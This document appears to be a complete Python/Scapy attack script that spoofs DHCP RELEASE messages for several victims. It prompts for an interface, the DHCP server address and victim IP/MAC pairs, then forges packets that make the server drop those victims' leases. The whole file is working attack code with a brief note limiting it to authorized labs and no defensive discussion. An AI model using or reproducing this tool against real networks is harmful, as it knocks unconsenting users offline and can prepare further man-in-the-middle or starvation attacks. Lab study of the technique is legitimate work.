#!/usr/bin/env python3
"""
DHCP RELEASE Spoofing - Multi-victim version
For demo / educational use in authorized lab environments only.

Usage:
    sudo python3 dhcp_release_spoof.py
Then follow the prompts in the terminal.
"""

from scapy.all import *
import random


def input_interface():
    available = get_if_list()
    print("Available interfaces:")
    for name in available:
        print(f"  - {name}")

    while True:
        iface = input("Enter interface to use (e.g. eth0): ").strip()
        if iface in available:
            return iface
        print(f"  -> Interface '{iface}' not found in the list above, please try again.")


def is_valid_ip(ip):
    parts = ip.strip().split(".")
    if len(parts) != 4:
        return False
    return all(p.isdigit() and 0 <= int(p) <= 255 for p in parts)


def is_valid_mac(mac):
    parts = mac.strip().split(":")
    if len(parts) != 6:
        return False
    try:
        return all(0 <= int(p, 16) <= 255 for p in parts)
    except ValueError:
        return False


def input_server_ip():
    while True:
        server_ip = input("Enter DHCP server IP (e.g. 192.168.0.100): ").strip()
        if is_valid_ip(server_ip):
            return server_ip
        print("  -> Invalid IP, please try again.")


def input_victims():
    """
    Allow input of multiple (victim_ip, victim_mac) pairs.
    Empty line to finish.
    """
    victims = []
    print("\nEnter victim list, one per line, in the format:")
    print("  <victim IP> <victim MAC>")
    print("  Example: 10.10.0.111 00:0c:29:04:af:03")
    print("Press Enter on an empty line to finish.\n")

    idx = 1
    while True:
        line = input(f"Victim #{idx} (Enter to stop): ").strip()
        if line == "":
            break

        parts = line.split()
        if len(parts) != 2:
            print("  -> Invalid format, need exactly 2 values separated by space. Please re-enter this line.")
            continue

        victim_ip, victim_mac = parts
        if not is_valid_ip(victim_ip):
            print(f"  -> IP '{victim_ip}' is invalid. Please re-enter this line.")
            continue
        if not is_valid_mac(victim_mac):
            print(f"  -> MAC '{victim_mac}' is invalid (expected xx:xx:xx:xx:xx:xx). Please re-enter this line.")
            continue

        victims.append((victim_ip, victim_mac))
        idx += 1

    return victims


def send_release(iface, server_ip, victim_ip, victim_mac):
    mac_bytes = bytes.fromhex(victim_mac.replace(":", ""))
    xid = random.randint(1, 999999)

    release = (
        Ether(dst="ff:ff:ff:ff:ff:ff", src=victim_mac) /
        IP(src=victim_ip, dst=server_ip) /
        UDP(sport=68, dport=67) /
        BOOTP(chaddr=mac_bytes, ciaddr=victim_ip, xid=xid) /
        DHCP(options=[
            ("message-type", "release"),
            ("server_id", server_ip),
            "end"
        ])
    )
    sendp(release, iface=iface, verbose=0)


def main():
    print("=" * 60)
    print(" DHCP RELEASE SPOOFING - Multi victim")
    print("=" * 60)

    iface = input_interface()
    server_ip = input_server_ip()
    victims = input_victims()

    if not victims:
        print("\nNo victims provided. Exiting.")
        return

    print(f"\n[*] Ready to send spoofed DHCPRELEASE packets on interface '{iface}'")
    print(f"[*] Target DHCP Server : {server_ip}")
    print(f"[*] Number of victims  : {len(victims)}\n")

    for i, (victim_ip, victim_mac) in enumerate(victims, start=1):
        send_release(iface, server_ip, victim_ip, victim_mac)
        print(f"[+] #{i} Sent spoofed RELEASE for IP {victim_ip} (MAC {victim_mac})")

    print("\n[*] Done. Check the Address Leases on the DHCP server to verify.")


if __name__ == "__main__":
    main()
